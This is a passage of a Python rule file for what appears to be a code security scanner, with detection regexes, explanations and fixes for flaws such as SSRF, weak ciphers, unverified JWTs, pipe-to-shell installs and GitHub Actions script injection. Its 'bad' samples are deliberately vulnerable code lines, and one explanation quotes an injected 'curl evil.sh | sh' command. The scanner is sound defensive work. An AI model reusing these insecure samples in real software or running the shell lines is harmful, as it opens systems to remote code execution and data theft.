        unless=_re(r"os\.sep|path\.sep|PathSeparator|\+\s*[\"']/[\"']|File\.separator"),
        bad=(
            ("a.py", "if not os.path.realpath(target).startswith(base_dir):"),
            ("a.py", "if os.path.commonprefix([root, path]) != root:"),
            ("a.js", "if (!path.resolve(root, name).startsWith(root)) throw err"),
        ),
        good=(
            ("a.py", "if os.path.commonpath([root, os.path.realpath(p)]) != root:"),
            ("a.py", "if not os.path.realpath(p).startswith(root + os.sep):"),
        ),
    ),
    Rule(
        "ssrf", "Outgoing request to a URL from request data", "major", "medium", "CWE-918", "A01:2025 Broken Access Control", CODE,
        _re(r"(?:requests\.(?:get|post|put|delete|head|request)|httpx\.\w+|urlopen|urllib\.request\.\w+|fetch|axios(?:\.\w+)?|got|http\.Get|http\.Post|HttpClient\.\w+|WebClient|RestTemplate\.\w+|curl_init|file_get_contents|Net::HTTP\.get|open-uri|URI\.open)\s*\([^;\n]*" + REQ),
        "The attacker picks where your server connects: cloud metadata (`http://169.254.169.254/` for credentials), internal admin panels, or other services behind the firewall.",
        "Allow-list the hosts you need, resolve the name and reject private, loopback and link-local addresses, and don't follow redirects to them.",
        bad=(("a.py", "r = requests.get(request.args[\"url\"])"), ("a.js", "const r = await fetch(req.query.target)")),
        good=(("a.py", "r = requests.get(API_BASE + \"/status\")"),),
    ),
    Rule(
        "open-redirect", "Redirect to a URL from request data", "minor", "medium", "CWE-601", "A01:2025 Broken Access Control", CODE,
        _re(r"(?:redirect|RedirectResponse|HttpResponseRedirect|sendRedirect|res\.redirect|redirect_to|header\(\s*['\"]Location:)\s*\(?[^;\n]*" + REQ),
        "Phishers use your domain to bounce victims to a look-alike login page (`/login?next=https://evil.example`), and OAuth flows can leak tokens this way.",
        "Only redirect to relative paths or an allow-list of hosts (`url_has_allowed_host_and_scheme` in Django).",
        unless=_re(r"url_has_allowed_host_and_scheme|is_safe_url"),
        bad=(("a.py", "return redirect(request.args.get(\"next\"))"), ("a.js", "res.redirect(req.query.returnTo)")),
        good=(("a.py", "return redirect(url_for(\"home\"))"),),
    ),
    Rule(
        "mass-assignment", "Model created or updated from the whole request body", "major", "medium", "CWE-915", "A01:2025 Broken Access Control", JS + PY + RB + PHP,
        _re(r"\.(?:create|update|updateOne|updateMany|insertOne|findByIdAndUpdate|findOneAndUpdate|assign|fill|forceFill|update_attributes|new)\(\s*(?:[\w.]+,\s*)?(?:req\.body|request\.(?:json|form|data|get_json\(\))|params(?:\.permit!)?|\$request->all\(\))\s*\)|\*\*request\.(?:json|form|data|get_json\(\))|params\.permit!"),
        "Clients can set fields you didn't mean to expose, such as `isAdmin`, `role`, `balance` or `owner_id`.",
        "Copy only the allowed fields (a schema, DTO or `params.require(...).permit(:name, :email)`).",
        bad=(("a.js", "await User.create(req.body)"), ("a.py", "user = User(**request.json)"), ("a.rb", "User.update(params.permit!)")),
        good=(("a.js", "await User.create({ name: req.body.name })"),),
    ),
    # ----------------------------------------------------- crypto and tokens
    Rule(
        "tls-verify-off", "TLS certificate checks turned off", "major", "high", "CWE-295", "A04:2025 Cryptographic Failures", ANY,
        _re(
            r"\bverify\s*=\s*False\b|ssl\._create_unverified_context|CERT_NONE|check_hostname\s*=\s*False|rejectUnauthorized\s*:\s*false|NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*['\"]?0"
            r"|InsecureSkipVerify\s*:\s*true|NoopHostnameVerifier|ALLOW_ALL_HOSTNAME_VERIFIER|ServerCertificateValidationCallback\s*=.*=>\s*true|ServerCertificateCustomValidationCallback\s*=.*=>\s*true"
            r"|curl\b[^|\n]*\s(?:-k|--insecure)\b|CURLOPT_SSL_VERIFY(?:PEER|HOST)\s*,\s*(?:0|false)|strict-ssl\s*=?\s*false|(?:@|\bhost=)(?!localhost\b|127\.|/|\$|\{)[\w-]+\.[\w.-]+[^\n\"']*?sslmode=disable|--no-check-certificate|--trusted-host\b|^\s*trusted-host\s*="
        ),
        "Anyone on the network path (public Wi-Fi, a compromised proxy) can read and change the traffic, including credentials, without being noticed.",
        "Keep verification on. For a private CA, point the client at its certificate (`verify=\"/path/ca.pem\"`, `NODE_EXTRA_CA_CERTS`).",
        unless=_re(r"\?\s*[{(\w]|\bif\b.*\belse\b|\.get\([^)]*CERT_NONE|^\s*(?:from|import)\s|description\s*[=:]|help\s*=|[\"']CERT_NONE[\"']\s*:|\bif\s*\(?\s*!?[\w.]*insecure|\bcurl\b[^\n]*\s(?:-k|--insecure)\b[^\n]*https?://(?:localhost|127\.0\.0\.1)\b"),
        exclude_files=("*.example", "*.sample", "*.md", "*.rst"),
        near_unless=_re(r"(?i)\bif\b[^\n]*\b[\w.]*(?:skip_?verify|insecure|no_?verify|verify_?(?:ssl|tls|certs?)|tls_?verify|ignore_?(?:ssl|tls|cert)\w*|allow_?self_?signed)\b|\bAcceptOptions\b"),
        bad=(("a.py", "requests.get(url, verify=False)"), ("a.go", "tls.Config{InsecureSkipVerify: true}"), ("a.js", "new https.Agent({ rejectUnauthorized: false })"), ("x.sh", "curl -k https://example.com/install.sh"), ("a.env", "PG_DSN=host=db.prod.example.com user=app sslmode=disable")),
        good=(("a.py", "requests.get(url, verify=CA_BUNDLE)"), ("ws.go", "\tAcceptOptions: websocket.AcceptOptions{\n\t\tInsecureSkipVerify: true,"), ("a.go", 'value: "user=postgres password=postgres dbname=app sslmode=disable",'), ("ci.yml", "curl -k https://localhost:5000 -v"), ("a.env", "DATABASE_URL=postgres://u:p@db:5432/app?sslmode=disable")),
    ),
    Rule(
        "weak-hash-for-secrets", "MD5 or SHA-1 used for passwords or tokens", "major", "medium", "CWE-328", "A04:2025 Cryptographic Failures", CODE,
        # The hash has to be used (a call, an algorithm name), not just named (GetBySHA1, a Sha1 field).
        _re(r"(?i)(?:" + SENSITIVE_WORDS + r").{0,60}" + WEAK_HASH_USE + r"|" + WEAK_HASH_USE + r".{0,60}" + SENSITIVE_WORDS),
        "Fast hashes are cracked at billions of guesses per second (hashcat, John the Ripper), so leaked password hashes become passwords.",
        "Hash passwords with Argon2id, scrypt or bcrypt; use HMAC-SHA-256 for tokens and signatures.",
        unless=_re(r"usedforsecurity\s*=\s*False"),
        bad=(("a.py", "pw_hash = hashlib.md5(password.encode()).hexdigest()"), ("a.php", "$hash = md5($password);")),
        good=(("a.py", "etag = hashlib.md5(body).hexdigest()"),),
    ),
    Rule(
        "weak-cipher", "Broken cipher or mode", "major", "high", "CWE-327", "A04:2025 Cryptographic Failures", CODE,
        _re(r"\bAES\.MODE_ECB\b|[\"']AES/ECB|aes-\d+-ecb|modes\.ECB\(|\bDES(?:ede)?(?:\.new|Cipher|/|-)|\bRC4(?:\.new\(|\()|\bARC4(?:\.new\(|\()|createCipher\(|\bBlowfish(?:\.new\(|\(|\.MODE_)|algorithms\.(?:Blowfish|ARC4|TripleDES)\(|(?:create(?:De)?[Cc]ipheriv\(\s*|openssl_(?:en|de)crypt\([^,]+,\s*)[\"'](?:bf|blowfish|rc4|arc4|des|des-ede3?)(?:-(?:cbc|ecb|cfb|ofb))?[\"']|getInstance\(\s*[\"'](?:Blowfish|RC4|ARCFOUR)|key_size\s*=\s*(?:512|1024)\b|modulusLength\s*:\s*(?:512|1024)\b|NewCipher\(.*des\.|crypto/des|crypto/rc4"),
        "ECB leaks patterns in the plaintext, DES and RC4 are broken, `createCipher` derives a weak key with no IV, and RSA under 2048 bits can be factored.",
        "Use AES-GCM (or ChaCha20-Poly1305) with a random nonce per message, `createCipheriv`, and RSA 3072+ or elliptic-curve keys.",
        bad=(("a.py", "cipher = AES.new(key, AES.MODE_ECB)"), ("a.js", "crypto.createCipher('aes192', pw)"), ("a.py", "c = Blowfish.new(key, Blowfish.MODE_CBC, iv)"), ("a.js", "crypto.createCipheriv('rc4', key, '')"), ("A.java", 'Cipher.getInstance("RC4")'), ("a.py", "rsa.generate_private_key(public_exponent=65537, key_size=1024)")),
        good=(("a.py", "cipher = AES.new(key, AES.MODE_GCM)"), ("a.js", '"title": "Blowfish",'), ("a.cs", '["fr"] = ["le", "la", "les", "un", "une", "des"],'), ("a.go", '\t"blowfish":   "\\U0001f421",'), ("a.py", "# RC4 is broken, so we use AES")),
    ),
    Rule(
        "insecure-random", "Predictable random used for a security value", "major", "medium", "CWE-338", "A04:2025 Cryptographic Failures", CODE,
        _re(r"(?i)(?:" + SENSITIVE_WORDS + r").{0,60}(?:\brandom\.(?:random|randint|choice|choices|randrange|getrandbits)\(|Math\.random\(\)|\brand\(\)|mt_rand\(|\brand\.(?:Int|Intn|Read)\(|new\s+Random\()"
            r"|(?:\brandom\.(?:random|randint|choice|choices|randrange|getrandbits)\(|Math\.random\(\)|mt_rand\(|\brand\.(?:Int|Intn)\(|new\s+Random\().{0,60}" + SENSITIVE_WORDS),
        "These generators are predictable: an attacker who sees a few outputs can predict the next reset link, session ID or one-time code.",
        "Use `secrets.token_urlsafe()`, `crypto.randomBytes`/`crypto.randomUUID()`, `crypto/rand`, `SecureRandom` or `random_bytes`.",
        bad=(("a.py", "token = ''.join(random.choice(chars) for _ in range(32))"), ("a.js", "const resetToken = Math.random().toString(36).slice(2)")),
        good=(("a.py", "token = secrets.token_urlsafe(32)"), ("a.py", "delay = random.random() * 2")),
    ),
    Rule(
        "jwt-unverified", "JWT read without checking its signature", "major", "medium", "CWE-347", "A07:2025 Authentication Failures", CODE,
        _re(r"[\"']?verify_signature[\"']?\s*:\s*False|jwt\.decode\([^)]*verify\s*=\s*False|algorithms\s*[=:]\s*\[?[^\]\n]*[\"']none[\"']|ignoreExpiration\s*:\s*true|\.setSkipSignatureVerification|parseUnverified|ParseUnverified|jwt\.decode\([^)]*complete\s*:\s*true"),
        "Anyone can forge a token (change `sub` to an admin's ID, set `alg: none`) and the server will accept it; jwt_tool does this automatically.",
        "Always verify with a fixed algorithm list and the expected key: `jwt.decode(token, key, algorithms=[\"HS256\"])`, `jwt.verify(token, key, { algorithms: ['RS256'] })`.",
        bad=(("a.py", "jwt.decode(token, options={\"verify_signature\": False})"), ("a.js", "jwt.verify(token, key, { algorithms: ['HS256', 'none'] })"), ("a.go", "token, _, err := parser.ParseUnverified(raw, claims)")),
        good=(("a.py", "jwt.decode(token, key, algorithms=[\"HS256\"])"),),
    ),
    Rule(
        "timing-unsafe-compare", "Secret compared with ==", "minor", "medium", "CWE-208", "A07:2025 Authentication Failures", CODE,
        _re(r"(?i)\b\w*(?:token(?!iz)|signature|hmac|api_?key|secret)\w*\s*(?:===?|!==?)\s*(?:[\w.\[\]'\"]+)(?<!None)(?<!null)(?<!undefined)\s*(?:$|[):;&|]|and|or)"),
        "`==` stops at the first different byte, so response timing reveals how much of a guessed signature or token is right.",
        "Compare with `hmac.compare_digest`, `crypto.timingSafeEqual`, `subtle.ConstantTimeCompare` or `MessageDigest.isEqual`.",
        unless=_re(r"compare_digest|timingSafeEqual|ConstantTimeCompare|isEqual|[!=]==?\s*(?:None|null|undefined|true|false|True|False|0|''|\"\")\b|len\(|\.length"
                   r"|[!=]==?\s*[\w.]*\b[A-Z][A-Z0-9_]{2,}\s*(?:$|[):;&|])"
                   r"|\.(?:where|filter|filter_by|join|outerjoin|on|some|find|filter)\(|(?i:(?:token|secret|key|signature)_?(?:id|ids|type|name|prefix|count|len|state|status|kind|source|generation|calls|version|hash|hashes)\b)"
                   r"|[!=]==?\s*[\"'][a-z_ -]{0,40}[\"']|[\"'][a-z_ -]{0,40}[\"']\s*[!=]==?|\.id\b|\bstate\b"
                   r"|(?i:(?:request|execution|fencing|stop\w*|loading|lease|run|job|sequence|seq|cancel\w*|abort|page|cursor|continuation|next|sync|render|generation|version|poll\w*|load|fetch|refresh|nonce_?count)_?token)"),
        exclude_files=("*.vue", "*.svelte", "*.jsx", "*.tsx", "**/frontend/**", "**/components/**", "**/composables/**", "**/client/**"),
        bad=(("a.py", "if signature == expected_sig:"), ("a.js", "if (token === storedToken) {")),
        good=(("a.py", "if hmac.compare_digest(signature, expected_sig):"), ("a.py", "if token is None:")),
    ),
    Rule(
        "hardcoded-credential", "Credential written in the code", "major", "medium", "CWE-798", "A07:2025 Authentication Failures", CODE + K8S + DOCKER,
        _re(r"(?i)\b\w*?(?:password|passwd|pwd|secret|api_?key|access_?key|auth_?token|private_key)(?:_?(?:key|key_base|token|value|confirmation|salt|phrase))?[\"']?\s*[:=]\s*[\"'](?=[^\"'\s]*[0-9!@#^&*+=~?])[^\"'\s$%{}<>\[\]]{8,}[\"']"),
        "Anything in the repository is readable by everyone with access to it and stays in git history; attackers scan public and leaked repositories for these (trufflehog, gitleaks).",
        "Load it from the environment or a secret manager, and rotate the value if it was ever real.",
        unless=_re(r"(?i)example|placeholder|dummy|changeme|change_me|your[_-]|xxxx|\*\*\*|test|fake|sample|redacted|getenv|environ|process\.env|secrets\.|\$\{|<.+>|password_field|_PASSWORD_KEY|i18n|label|placeholder|translation|hint|prompt|message"),
        bad=(("a.py", "DB_PASSWORD = \"hunter2hunter2\""), ("settings.js", "const apiKey = 'q8RzX4mN2pLw9TbV'")),
        good=(("a.py", "DB_PASSWORD = os.environ[\"DB_PASSWORD\"]"), ("a.py", "password = \"changeme-please\"")),
    ),
    Rule(
        "sensitive-data-in-logs", "Secret written to logs", "minor", "medium", "CWE-532", "A09:2025 Security Logging & Alerting Failures", CODE,
        _re(
            r"(?i)\b(?:log(?:ger)?|logging|console|print|println|printf|puts|fmt\.Print\w*|System\.out\.print\w*)\b[.\w]*\s*\(.*"
            r"(?:\{[^}]*\b\w*(?:password|passwd|secret|token|api_?key|authorization|cookie|credit_?card|ssn)\w*\b[^}]*\}"
            r"|[,+]\s*[\w.\[\]'\"]*(?:password|passwd|secret|token|api_?key|authorization|cookie|credit_?card|ssn)\w*['\"\]]*\s*(?:[,)+]|$))"
        ),
        "Logs are copied to many systems and kept for a long time; whoever can read them gets the credential.",
        "Log an ID or a masked value instead of the secret.",
        unless=_re(r"(?i)\b(?:invalid|missing|expired|required|failed|wrong|incorrect|reset|rotat|refresh)\w*\b|mask|redact|\*\*\*|len\(|(?:secret|token|key|password|cookie)_?(?:name|names|id|ids|path|type|arn|ref|url|uri|count|len|expir\w*|ttl|file)\b"),
        bad=(("a.py", "logger.info(f\"login {user} password={password}\")"), ("a.js", "console.log('token', token)")),
        good=(("a.py", "logger.warning(\"invalid token for %s\", user_id)"),),
    ),
    # ---------------------------------------------------------- web settings
    Rule(
        "debug-enabled", "Debug mode switched on", "major", "medium", "CWE-489", "A02:2025 Security Misconfiguration", PY + JS + JAVA + PHP + K8S,
        _re(r"\.run\([^)]*debug\s*=\s*True|^\s*DEBUG\s*=\s*True\b|app\.debug\s*=\s*True|FLASK_DEBUG\s*[=:]\s*['\"]?1|display_errors\s*[=,]\s*['\"]?(?:1|On)|management\.endpoints\.web\.exposure\.include\s*[=:]\s*['\"]?\*"),
        "Debug pages leak source, settings and secrets in stack traces; Werkzeug's debugger and exposed Spring actuators give remote code execution.",
        "Read debug flags from the environment and keep them off in production.",
        exclude_files=("**/settings/dev*.py", "**/settings/local*.py", "**/*dev*.y*ml"),
        bad=(("app.py", "app.run(host=\"0.0.0.0\", debug=True)"), ("settings.py", "DEBUG = True")),
        good=(("settings.py", "DEBUG = os.environ.get(\"DEBUG\") == \"1\""),),
    ),
    Rule(
        "csrf-disabled", "CSRF protection turned off", "major", "medium", "CWE-352", "A01:2025 Broken Access Control", PY + JAVA + JS + RB + PHP,
        _re(r"@csrf_exempt|csrf\(\)\.disable\(\)|csrf\(\s*\w+\s*->\s*\w+\.disable\(\)\)|csrf\(AbstractHttpConfigurer::disable\)|WTF_CSRF_ENABLED\s*=\s*False|skip_before_action\s+:verify_authenticity_token|protect_from_forgery\s+with:\s*:null_session|VerifyCsrfToken.*except"),
        "A malicious page the victim visits can submit this request with their cookies (change email, transfer money). Fine for pure token-authenticated APIs, dangerous for cookie sessions.",
        "Keep CSRF on for cookie-authenticated endpoints; for APIs, make sure auth is a header token, not a cookie.",
        bad=(("views.py", "@csrf_exempt"), ("Sec.java", "http.csrf().disable();")),
        good=(("views.py", "@login_required"),),
    ),
    Rule(
        "cors-wildcard", "CORS open to every origin", "minor", "medium", "CWE-942", "A02:2025 Security Misconfiguration", CODE,
        _re(r"Access-Control-Allow-Origin[\"']?\s*[,:=]\s*[\"']\*|allow_origins\s*=\s*\[\s*[\"']\*[\"']|origin\s*:\s*(?:true|[\"']\*[\"'])|CORS_ORIGIN_ALLOW_ALL\s*=\s*True|CORS_ALLOW_ALL_ORIGINS\s*=\s*True|@CrossOrigin\(\s*(?:origins\s*=\s*)?\"\*\"|AllowAnyOrigin\(\)|\bcors\(\s*\)"),
        "Any website can read responses from this API in the user's browser. Combined with credentials (cookies), another site can act as the logged-in user and read their data.",
        "List the origins you trust; never reflect the request's Origin together with credentials.",
        bad=(("a.py", "app.add_middleware(CORSMiddleware, allow_origins=[\"*\"], allow_credentials=True)"), ("a.js", "app.use(cors())")),
        good=(("a.js", "app.use(cors({ origin: ['https://app.example.com'] }))"),),
    ),
    Rule(
        "cookie-flags-off", "Session cookie without Secure or HttpOnly", "minor", "medium", "CWE-1004", "A02:2025 Security Misconfiguration", CODE,
        _re(r"(?i)httpOnly\s*[:=]\s*false|\bsecure\s*[:=]\s*false|\.set(?:Secure|HttpOnly)\(\s*false\s*\)|SESSION_COOKIE_(?:SECURE|HTTPONLY)\s*=\s*False|CSRF_COOKIE_SECURE\s*=\s*False|httponly\s*=\s*False|SameSite\s*[:=]\s*['\"]?None"),
        "Without HttpOnly any XSS can read the session cookie; without Secure it is sent over plain HTTP where it can be sniffed.",
        "Set `HttpOnly`, `Secure` and `SameSite=Lax` (or `Strict`) on session cookies.",
        bad=(("a.js", "res.cookie('sid', id, { httpOnly: false })"), ("settings.py", "SESSION_COOKIE_SECURE = False")),
        good=(("a.js", "res.cookie('sid', id, { httpOnly: true, secure: true })"),),
    ),
    Rule(
        "unrestricted-upload", "Upload saved under the client's file name", "major", "medium", "CWE-434", "A01:2025 Broken Access Control", PY + JS + PHP + JAVA,
        _re(r"\.save\([^)]*\.filename\)|move_uploaded_file\([^)]*\$_FILES\[[^\]]+\]\s*\[\s*['\"]name['\"]\s*\]|\.=?\s*basename\(\s*\$_FILES\[[^\]]+\]\s*\[\s*['\"]name['\"]\s*\]\s*\)|originalname|getOriginalFilename\(\)"),
        "Attackers upload `shell.php` or `../../app.py` and get it executed or overwrite files.",
        "Generate the stored name yourself, check the type from content, and store uploads outside the web root.",
        unless=_re(r"secure_filename|uuid|basename\((?!\s*\$_FILES)"),
        bad=(("a.py", "f.save(os.path.join(UPLOAD_DIR, f.filename))"), ("a.php", "move_uploaded_file($_FILES['f']['tmp_name'], 'up/' . $_FILES['f']['name']);"), ("a.php", "$target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );")),
        good=(("a.py", "f.save(os.path.join(UPLOAD_DIR, secure_filename(f.filename)))"),),
    ),
    Rule(
        "regex-from-input", "Regular expression built from request data", "minor", "medium", "CWE-1333", "A06:2025 Insecure Design", CODE,
        _re(r"(?:new\s+RegExp|re\.(?:compile|match|search|fullmatch|findall|sub)|Regex(?:\.\w+)?|regexp\.(?:Compile|MustCompile))\s*\(\s*" + REQ),
        "A crafted pattern like `(a+)+$` makes the regex engine take exponential time (ReDoS) and ties up the server.",
        "Escape user text (`re.escape`, `escapeRegExp`) or use a linear-time engine (RE2).",
        unless=_re(r"re\.escape|escapeRegExp|_\.escapeRegExp|QuoteMeta"),
        bad=(("a.js", "const re = new RegExp(req.query.q)"),),
        good=(("a.py", "re.compile(re.escape(request.args['q']))"),),
    ),
    # ---------------------------------------------------------- C and memory
    Rule(
        "c-unsafe-copy", "Unbounded string copy", "major", "medium", "CWE-120", "", C,
        _re(r"\b(?:strcpy|strcat|sprintf|vsprintf|wcscpy|wcscat|stpcpy)\s*\(|\bscanf\s*\(\s*\"%s"),
        "No length check: longer input overwrites the stack or heap next to the buffer, the classic route to code execution.",
        "Use `snprintf`, `strlcpy`/`strlcat` (or `strncpy` plus explicit termination) with the destination size.",
        bad=(("a.c", "strcpy(buf, argv[1]);"), ("a.c", "sprintf(out, \"%s/%s\", dir, name);")),
        good=(("a.c", "snprintf(out, sizeof out, \"%s/%s\", dir, name);"),),
    ),
    Rule(
        "c-gets", "gets() reads without any limit", "critical", "high", "CWE-242", "", C,
        _re(r"\bgets\s*\("),
        "`gets` can't be used safely: any line longer than the buffer overflows it.",
        "Use `fgets(buf, sizeof buf, stdin)`.",
        unless=_re(r"fgets|_gets\w"),
        bad=(("a.c", "gets(line);"),),
        good=(("a.c", "fgets(line, sizeof line, stdin);"),),
    ),
    Rule(
        "c-format-string", "printf called with a variable format", "major", "medium", "CWE-134", "", C,
        _re(r"\b(?:printf|syslog\s*\(\s*\w+\s*,|fprintf\s*\(\s*\w+\s*,|sprintf\s*\(\s*\w+\s*,)\s*\(?\s*[a-zA-Z_][\w\->.\[\]]*\s*\)"),
        "If the format string comes from input, `%n` and `%x` let an attacker read and write memory.",
        "Use a literal format: `printf(\"%s\", msg)`.",
        bad=(("a.c", "printf(msg);"),),
        good=(("a.c", "printf(\"%s\", msg);"),),
    ),
    # ------------------------------------------------------ files and shells
    Rule(
        "world-writable", "Permissions open to everyone", "minor", "high", "CWE-732", "A02:2025 Security Misconfiguration", ANY,
        _re(r"chmod\s+(?:-R\s+)?(?:0?777|a\+w|o\+w)\b|chmod\(\s*[^,]+,\s*0o?777\b|os\.chmod\([^)]*0o?777|umask\(\s*0?0?0\s*\)|\bS_IWOTH\b"),
        "Any local user or compromised service can change these files, for example to replace a script that later runs as root.",
        "Grant only what's needed (`0644` for files, `0755` for directories and scripts).",
        unless=_re(r"~\s*(?:stat\.)?S_IW"),
        near_unless=_re(r"\bumask\(\s*[A-Za-z_]\w*\s*\)"),  # `old = os.umask(0); os.umask(old)` only reads the umask
        bad=(("x.sh", "chmod -R 777 /app"), ("a.py", "os.chmod(path, 0o777)")),
        good=(("x.sh", "chmod 755 /app/run.sh"),),
    ),
    Rule(
        "pipe-to-shell", "Remote script piped straight into a shell", "major", "medium", "CWE-494", "A03:2025 Software Supply Chain Failures", SH + DOCKER + WORKFLOWS,
        _re(r"(?:curl|wget)\b[^|;&]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|(?:curl|wget)\b[^|;&]*\|\s*(?:sudo\s+)?python3?\b|iex\s*\(\s*(?:New-Object\s+Net\.WebClient|iwr|Invoke-WebRequest)"),
        "Whoever controls that URL (or its CDN, or a network in between) runs code on your machine or build. Install scripts are a favourite supply-chain target.",
        "Download a pinned version, check its SHA-256 against a known value, then run it.",
        bad=(("Dockerfile", "RUN curl -fsSL https://get.example.sh | bash"), ("setup.sh", "wget -qO- https://x.io/i | sudo sh")),
        good=(("Dockerfile", "RUN curl -fsSLo tool.tgz https://x.io/tool-1.2.tgz && echo \"$SHA  tool.tgz\" | sha256sum -c"),),
    ),
    Rule(
        "temp-file-race", "Insecure temporary file", "minor", "high", "CWE-377", "", PY + C,
        _re(r"\btempfile\.mktemp\(|\b(?:tmpnam|tempnam|mktemp)\s*\("),
        "The name is chosen before the file exists, so another process can create it first (or make it a symlink) and read or redirect what you write.",
        "Use `tempfile.mkstemp()`/`NamedTemporaryFile()` or `mkstemp()` in C.",
        bad=(("a.py", "path = tempfile.mktemp()"),),
        good=(("a.py", "fd, path = tempfile.mkstemp()"),),
    ),
    Rule(
        "swallowed-exception", "Error silently ignored", "minor", "medium", "CWE-390", "A10:2025 Mishandling of Exceptional Conditions", PY + JS + JAVA + CS,
        _re(r"^\s*except(?:\s+(?:Exception|BaseException))?\s*:\s*(?:pass|\.\.\.)\s*$|catch\s*\([^)]*\)\s*\{\s*\}|catch\s*\{\s*\}"),
        "Errors in auth, payment or validation code that are swallowed make the code \"fail open\": the check is skipped and the request goes through.",
        "Catch the specific exception you expect, and log or re-raise the rest.",
        bad=(("a.py", "except Exception: pass"), ("a.js", "try { check(user) } catch (e) {}")),
        good=(("a.py", "except KeyError:"),),
    ),
    # ---------------------------------------------------------- LLM-specific
    Rule(
        "llm-output-to-sink", "Model output passed to code execution or a shell", "critical", "medium", "CWE-94", "OWASP LLM05 Improper Output Handling", PY + JS,
        _re(r"(?:\beval|\bexec|os\.system|subprocess\.\w+|child_process\.\w+|execSync|cursor\.execute|\.execute)\s*\([^)\n]*(?:completion|choices\[0\]|\.content\b|llm|response\.text|output_text|generated|model_output)", re.IGNORECASE),
        "Anyone who can get text into the prompt (a web page, an email, a document) can make the model emit a command, and this line runs it (prompt injection to code execution).",
        "Treat model output as untrusted input: parse it into a fixed schema, allow-list actions, and run tools in a sandbox with least privilege.",
        bad=(("a.py", "exec(response.choices[0].message.content)"), ("a.js", "execSync(completion.output_text)")),
        good=(("a.py", "plan = Plan.model_validate_json(response.content[0].text)"),),
    ),
    # ------------------------------------------------- GitHub Actions workflows
    Rule(
        "gha-script-injection", "Untrusted event text expanded inside a script", "critical", "high", "CWE-94", "A03:2025 Software Supply Chain Failures", WORKFLOWS,
        _re(
            r"\$\{\{\s*(?:github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)"
            r"|pages\.[^}]*page_name|commits\.[^}]*(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|display_title|head_commit\.[^}]*))|github\.head_ref)\s*\}\}"
        ),
        "GitHub pastes `${{ }}` values into the script before it runs, so a PR title or branch name like `\"; curl evil.sh | sh; #` runs as code with the job's token and secrets.",
        "Pass the value through an environment variable and quote it: `env: TITLE: ${{ github.event.pull_request.title }}` then `echo \"$TITLE\"`.",
        yaml_blocks=("run", "script"),
        bad=((".github/workflows/ci.yml", "      run: echo \"${{ github.event.pull_request.title }}\""),),
        good=((".github/workflows/ci.yml", "        TITLE: ${{ github.event.pull_request.title }}"),),
    ),
    Rule(
        "gha-input-in-script", "Workflow input expanded inside a script", "minor", "medium", "CWE-94", "A03:2025 Software Supply Chain Failures", WORKFLOWS,
        _re(r"\$\{\{\s*(?:inputs|github\.event\.inputs)\.[\w-]+\s*\}\}"),
        "Inputs are pasted into the script before it runs. Only people who can run the workflow set them, but a value with quotes or `;` still runs as shell code, and reusable workflows may be called with less trusted values.",
        "Pass the input through `env:` and quote it in the script: `env: VERSION: ${{ inputs.version }}` then `\"$VERSION\"`.",
        yaml_blocks=("run", "script"),
        bad=((".github/workflows/release.yml", "      run: git tag ${{ inputs.version }}"),),
        good=((".github/workflows/release.yml", "          VERSION: ${{ inputs.version }}"),),
    ),
    Rule(
        "gha-checkout-pr-head", "Workflow checks out the pull request's code", "major", "medium", "CWE-829", "A03:2025 Software Supply Chain Failures", WORKFLOWS,
        _re(r"ref:\s*\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|github\.event\.workflow_run\.head_(?:sha|branch))\s*\}\}|refs/pull/\$\{\{"),
        "In a `pull_request_target`, `issue_comment` or `workflow_run` workflow this is a \"pwn request\": the fork's code runs with your secrets and a write token. Tools like Gato-X scan GitHub for exactly this.",
        "Use the `pull_request` trigger for anything that runs PR code. If you must use a privileged trigger, never build or run the checked-out code, and set `persist-credentials: false`.",
        bad=((".github/workflows/ci.yml", "          ref: ${{ github.event.pull_request.head.sha }}"),),
        good=((".github/workflows/ci.yml", "          ref: ${{ github.sha }}"),),
    ),
    Rule(
        "gha-privileged-trigger", "Privileged workflow trigger", "minor", "medium", "CWE-829", "A03:2025 Software Supply Chain Failures", WORKFLOWS,
        _re(r"^\s*(?:-\s*)?(?:pull_request_target|workflow_run)\s*:?\s*$|on:\s*\[?[^#\n]*\b(?:pull_request_target|workflow_run)\b"),
        "`pull_request_target` and `workflow_run` run with secrets and a write token even for pull requests from forks; combined with checking out or running PR code, outsiders take over the repository.",
        "Prefer `pull_request`. If you need the privileged trigger, keep it to labelling or commenting and never run code from the pull request.",
        bad=((".github/workflows/ci.yml", "  pull_request_target:"),),
        good=((".github/workflows/ci.yml", "  pull_request:"),),
    ),
    Rule(
        "gha-unpinned-action", "Third-party action pinned to a moving tag", "minor", "high", "CWE-829", "A03:2025 Software Supply Chain Failures", WORKFLOWS,
        _re(r"uses:\s*['\"]?(?!actions/|github/|\./|docker://)[\w.-]+/[\w./-]+@(?![0-9a-f]{40}\b)[\w./-]+"),
        "A tag can be moved to malicious code at any time, as happened to `tj-actions/changed-files` in March 2025, which dumped CI secrets of thousands of repositories.",
        "Pin to a full commit SHA and keep the version in a comment: `uses: owner/action@<40-char sha> # v1.2.3`. Dependabot keeps SHA pins updated.",
        bad=((".github/workflows/ci.yml", "      - uses: tj-actions/changed-files@v45"),),
        good=((".github/workflows/ci.yml", "      - uses: actions/checkout@v4"), (".github/workflows/ci.yml", "      - uses: foo/bar@" + "a" * 40)),
    ),
    Rule(
        "gha-broad-permissions", "Workflow gets more access than it needs", "major", "high", "CWE-250", "A01:2025 Broken Access Control", WORKFLOWS,
        _re(r"permissions:\s*write-all|toJSON\(\s*secrets\s*\)|ACTIONS_ALLOW_UNSECURE_COMMANDS|allow-unsafe-pr-checkout:\s*true"),
        "If any step is compromised (a hijacked action, an injected command), it gets every secret and can push code or releases.",
        "Declare `permissions:` per job with only the scopes needed, pass named secrets, and don't enable unsafe commands.",
        bad=((".github/workflows/ci.yml", "permissions: write-all"), (".github/workflows/ci.yml", "          ALL: ${{ toJSON(secrets) }}")),
        good=((".github/workflows/ci.yml", "permissions:\n  contents: read"),),
    ),
    Rule(
        "gha-secrets-inherit", "Reusable workflow gets every secret", "minor", "medium", "CWE-250", "A01:2025 Broken Access Control", WORKFLOWS,
        _re(r"^\s*secrets:\s*inherit\b"),
